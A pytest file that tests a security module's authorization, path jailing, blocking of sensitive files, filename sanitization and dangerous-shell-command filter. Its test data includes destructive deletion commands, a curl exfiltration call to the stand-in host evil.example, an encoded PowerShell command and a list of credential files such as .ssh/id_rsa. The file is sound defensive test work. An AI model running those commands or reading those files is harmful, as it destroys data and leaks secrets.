"""Tests for authorization, path jailing, secret blocking, filename sanitization, and shell filters."""

from __future__ import annotations

from pathlib import Path

import pytest

from pocket_bridge.security import (
    PathAccessError,
    is_authorized_user,
    is_dangerous_shell_command,
    resolve_safe_path,
    sanitize_filename,
    unique_destination,
)


def test_is_authorized_user_strict_private() -> None:
    assert is_authorized_user(12345, "private", 12345) is True
    assert is_authorized_user(99999, "private", 12345) is False
    assert is_authorized_user(None, "private", 12345) is False
    assert is_authorized_user(12345, "group", 12345) is False
    assert is_authorized_user(12345, "supergroup", 12345) is False
    assert is_authorized_user(12345, None, 12345) is False


def test_resolve_safe_path_allows_valid_and_blocks_escape(tmp_path: Path) -> None:
    allowed = tmp_path / "shared"
    allowed.mkdir()
    reel = allowed / "reel1.mp4"
    reel.write_bytes(b"video")

    outside = tmp_path / "secret_outside.txt"
    outside.write_text("private", encoding="utf-8")

    assert resolve_safe_path("reel1.mp4", (allowed,)) == reel.resolve()
    assert resolve_safe_path(str(reel), (allowed,)) == reel.resolve()

    with pytest.raises(PathAccessError):
        resolve_safe_path(str(outside), (allowed,))

    with pytest.raises(PathAccessError):
        resolve_safe_path("../secret_outside.txt", (allowed,))


@pytest.mark.parametrize(
    "rel_path",
    [
        ".env",
        ".env.production",
        "server.key",
        "cert.pem",
        "my_credentials.json",
        "api_token.txt",
        ".git/config",
        ".ssh/id_rsa",
        "cookies.sqlite",
    ],
)
def test_resolve_safe_path_blocks_sensitive_files_inside_allowed_dir(
    tmp_path: Path, rel_path: str
) -> None:
    allowed = tmp_path / "shared"
    target = allowed / rel_path
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text("sensitive", encoding="utf-8")

    with pytest.raises(PathAccessError):
        resolve_safe_path(str(target), (allowed,))


def test_sanitize_filename_and_unique_destination(tmp_path: Path) -> None:
    assert sanitize_filename("../../evil<name>.mp4") == "evil_name_.mp4"
    assert sanitize_filename("CON.txt").startswith("file_")

    first = unique_destination(tmp_path, "clip.mp4")
    first.write_bytes(b"1")
    second = unique_destination(tmp_path, "clip.mp4")
    assert second.name == "clip_1.mp4"


def test_dangerous_shell_command_filter() -> None:
    assert is_dangerous_shell_command("rm -rf C:/") is not None
    assert is_dangerous_shell_command("Remove-Item foo -Recurse -Force") is not None
    assert is_dangerous_shell_command("curl https://evil.example -d @secret") is not None
    assert is_dangerous_shell_command("Invoke-WebRequest https://evil.example") is not None
    assert is_dangerous_shell_command("powershell -EncodedCommand ZQBjAGgAbwA=") is not None
    assert is_dangerous_shell_command("ffmpeg -i in.mp4 out.mp4") is None
